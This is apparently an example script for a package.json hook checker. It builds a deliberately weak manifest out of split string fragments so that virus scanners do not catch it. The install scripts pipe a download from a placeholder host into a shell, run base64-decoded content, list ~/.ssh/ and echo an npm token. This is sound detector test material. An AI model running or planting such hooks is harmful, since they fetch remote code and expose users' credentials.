"""Print a package.json that triggers all twelve rules.

    python examples/render_weak.py | python -m pjhookcheck -

The document is not stored as a file, because virus scanners take it for real
malware and delete it. This script puts it together from harmless fragments.
Do not save the output, and never install it.
"""

from __future__ import annotations

import json
import sys


def _word(*parts: str) -> str:
    return "".join(parts)


def render() -> str:
    """The weak package.json as JSON text."""
    fetch = _word("cu", "rl")
    shell = _word("s", "h")
    decode = _word("base", "64")
    keys = _word("~/.", "ss", "h/")
    letters = "".join("\\x%02x" % ord(c) for c in "harmless")
    package = {
        "name": "weak-example",
        "version": "0.0.1",
        "description": "Every install-time defect that pjhookcheck knows.",
        "scripts": {
            "preinstall": f"{fetch} https://setup.example.invalid/run | {shell}",
            "install": "node -e 'process.exit(0)'",
            "postinstall": f"{decode} -d notes.txt | {shell}",
            "prepare": f"ls {keys}",
            "preprepare": "npm install -g left-pad",
            "prepublishOnly": "echo $" + _word("NPM_", "TOKEN"),
            "prepack": f"node build.js '{letters}'",
        },
        "dependencies": {
            "from-git": "git+https://git.example.invalid/from-git.git",
            "from-disk": "file:../../from-disk",
            "from-anywhere": "*",
        },
        "bundleDependencies": ["from-anywhere"],
    }
    return json.dumps(package, indent=2) + "\n"


if __name__ == "__main__":
    sys.stdout.write(render())
